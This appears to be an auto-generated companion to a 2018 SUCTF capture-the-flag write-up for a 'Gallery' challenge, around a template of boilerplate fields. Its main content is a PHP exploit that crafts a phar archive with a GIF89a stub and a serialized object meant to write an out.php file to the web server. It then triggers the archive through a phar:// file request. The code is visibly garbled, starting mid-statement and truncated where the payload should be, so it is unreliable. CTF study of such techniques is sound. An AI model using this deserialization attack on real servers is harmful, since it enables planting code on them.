# Gallery Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-88E7CA9A69920370`
> Repository: susers/Writeups
> Original path: 2018/SUCTF招新赛_东南大学出题部分/gallery/writeup/README.md
> Source: https://github.com/susers/Writeups/blob/2b7977525e55889777895ac24b38ec87ca923d70/2018/SUCTF招新赛_东南大学出题部分/gallery/writeup/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** 2018
**Difficulty:** 

## Description

Public 2018 write-up for Gallery Writeup.

## Concept

Public 2018 write-up for Gallery Writeup.

## Objective

Reproduce the documented solution for Gallery Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```php
current_dir=$dir;
		 if(!is_dir($dir))@mkdir($dir);
	 }

	 private function _log($message){
		 array_push($this->actions,'['.date('y-m-d h:i:s',time()).']'.$message);
	 }

	 public function pics(){
		 log('list pics');
		 $pics=[];
		 foreach(scandir($dir) as $item){
			 if(in_array(substr($item,-4),$whitelist))
				 array_push($pics,$current_dir."/".$item);
		 }
		 return $pics;
	 }
	 public function upload_pic(){
		 _log('upload pic');
		 $file=$_FILES['file']['name'];
		 if(!in_array(substr($file,-4),$this->whitelist)){
			 _log('unsafe deal:upload filename '.$file);
			 return;
		 }
		 $newname=md5($file).substr($file,-4);
		 move_uploaded_file($_FILES['file']['tmp_name'],$current_dir.'/'.$newname);
	 }
	 public function get_pic($picname){
		 _log('get pic'.$picname);
		 if(!file_exists($picname))
			 return '';
		 else return file_get_contents($picname);
	 }
	 public function __destruct(){
		 $fp=fopen($this->current_dir.'/'.$this->logfile,"a+");
		 foreach($this->actions as $act){
			 fwrite($fp,$act."\n");
		 }
		 fclose($fp);
	 }

	 public function gen(){
		 @rmdir($this->current_dir);
		 $this->current_dir="/var/www/html/sandbox/1b5337d0c8ad813197b506146d8d503d/"; //md5($_SERVER['REMOTE_ADDR'])
		 $this->logfile='out.php';
		 $this->actions=['startBuffering();
		 $phar->setStub("GIF89a".""); //设置stub，增加gif文件头用以欺骗检测
		 $phar->setMetadata($this); //将自定义meta-data存入manifest
		 $phar->addFromString("test.txt", "test"); //添加要压缩的文件
			     //签名自动计算
		 $phar->stopBuffering();
			 //    

	 }
 }

$pic=new PicManager('/var/www/html/sandbox');
$pic->gen();
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
?act=get&file=phar:///上传后的图片路径

## Source

- Repository: `susers/Writeups`
- Path: `2018/SUCTF招新赛_东南大学出题部分/gallery/writeup/README.md`
- Commit: `2b7977525e55889777895ac24b38ec87ca923d70`
- URL: https://github.com/susers/Writeups/blob/2b7977525e55889777895ac24b38ec87ca923d70/2018/SUCTF招新赛_东南大学出题部分/gallery/writeup/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
